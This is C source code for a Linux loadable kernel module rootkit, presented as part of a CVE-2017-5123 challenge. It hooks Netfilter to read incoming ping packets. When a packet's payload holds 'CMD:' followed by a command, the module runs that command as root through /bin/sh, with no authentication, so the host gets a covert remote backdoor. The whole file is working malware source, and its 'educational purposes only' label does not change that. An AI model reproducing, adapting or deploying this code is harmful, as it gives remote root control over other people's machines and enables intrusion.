/*
 * rootkit.c - Loadable Kernel Module (LKM) Rootkit
 * 
 * Uses a Netfilter hook to intercept incoming ICMP (ping) packets.
 * If the ping data field contains "CMD:<command>", the command is
 * executed as root using call_usermodehelper().
 *
 * Part of CVE-2017-5123 challenge - for educational purposes only.
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/netfilter.h>
#include <linux/netfilter_ipv4.h>
#include <linux/ip.h>
#include <linux/icmp.h>
#include <linux/skbuff.h>
#include <linux/init.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("Yahya");
MODULE_DESCRIPTION("ICMP Rootkit - Educational purposes only");

#define MAGIC_CMD "CMD:"
#define MAGIC_LEN 4

static struct nf_hook_ops icmp_hook_ops;

static unsigned int icmp_hook(void *priv,
                              struct sk_buff *skb,
                              const struct nf_hook_state *state)
{
    struct iphdr  *ip_header;
    struct icmphdr *icmp_header;
    unsigned char *data;
    int data_len;
    char command[256];
    int i;

    /* Debug: hook is being called */
    printk(KERN_INFO "rootkit: hook called!\n");

    ip_header = ip_hdr(skb);
    if (!ip_header)
        return NF_ACCEPT;

    /* Debug: print protocol number */
    printk(KERN_INFO "rootkit: protocol=%d\n", ip_header->protocol);

    /* Check if ICMP (protocol 1) */
    if (ip_header->protocol != IPPROTO_ICMP)
        return NF_ACCEPT;

    printk(KERN_INFO "rootkit: is ICMP!\n");

    /* Make sure we can access the full packet data in contiguous memory */
    if (skb_linearize(skb) < 0)
        return NF_ACCEPT;

    /* Re-get headers after linearize (pointers may have changed) */
    ip_header = ip_hdr(skb);
    icmp_header = (struct icmphdr *)((unsigned char *)ip_header + ip_header->ihl * 4);

    if (!icmp_header)
        return NF_ACCEPT;

    /* Debug: print ICMP type */
    printk(KERN_INFO "rootkit: icmp type=%d\n", icmp_header->type);

    /* Check if Echo Request (type 8) */
    if (icmp_header->type != ICMP_ECHO)
        return NF_ACCEPT;

    printk(KERN_INFO "rootkit: is ECHO request!\n");

    /* Get data after ICMP header */
    data = (unsigned char *)icmp_header + sizeof(struct icmphdr);
    data_len = ntohs(ip_header->tot_len) - ip_header->ihl * 4 - sizeof(struct icmphdr);

    /* Debug: print data length */
    printk(KERN_INFO "rootkit: data_len=%d\n", data_len);

    if (data_len <= 0)
        return NF_ACCEPT;

    /* Debug: print first 16 bytes of data as hex */
    printk(KERN_INFO "rootkit: first bytes: %02x %02x %02x %02x %02x %02x %02x %02x\n",
           data[0], data[1], data[2], data[3],
           data[4], data[5], data[6], data[7]);

    /* The ping -p option repeats the pattern to fill the data field.
     * The first 8 bytes may be a timestamp, then our pattern starts.
     * We search through ALL the data for our magic string "CMD:" */

    for (i = 0; i < data_len - MAGIC_LEN; i++) {
        if (memcmp(data + i, MAGIC_CMD, MAGIC_LEN) == 0) {
            /* Found CMD: at position i */
            int cmd_len;

            printk(KERN_INFO "rootkit: CMD found at offset %d!\n", i);

            cmd_len = data_len - i - MAGIC_LEN;
            if (cmd_len <= 0 || cmd_len >= (int)sizeof(command) - 1)
                return NF_ACCEPT;

            memcpy(command, data + i + MAGIC_LEN, cmd_len);
            command[cmd_len] = '\0';

            /* Remove any trailing garbage or non-printable padding */
            for (cmd_len = cmd_len - 1; cmd_len >= 0; cmd_len--) {
                if (command[cmd_len] == '\0' ||
                    command[cmd_len] < 0x20 ||
                    command[cmd_len] > 0x7e) {
                    command[cmd_len] = '\0';
                } else {
                    break;
                }
            }

            printk(KERN_INFO "rootkit: executing command: %s\n", command);

            /* Execute command as root using call_usermodehelper */
            {
                char *argv[] = {"/bin/sh", "-c", command, NULL};
                char *envp[] = {"HOME=/", "PATH=/sbin:/bin:/usr/sbin:/usr/bin", NULL};
                call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
            }

            return NF_ACCEPT;
        }
    }

    printk(KERN_INFO "rootkit: no CMD found in data\n");
    return NF_ACCEPT;
}

static int __init rootkit_init(void)
{
    icmp_hook_ops.hook     = icmp_hook;
    icmp_hook_ops.pf       = PF_INET;
    icmp_hook_ops.hooknum  = NF_INET_LOCAL_IN;
    icmp_hook_ops.priority = NF_IP_PRI_FIRST;

    nf_register_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module loaded, ICMP hook active\n");
    return 0;
}

static void __exit rootkit_exit(void)
{
    nf_unregister_net_hook(&init_net, &icmp_hook_ops);
    printk(KERN_INFO "rootkit: module unloaded, ICMP hook removed\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
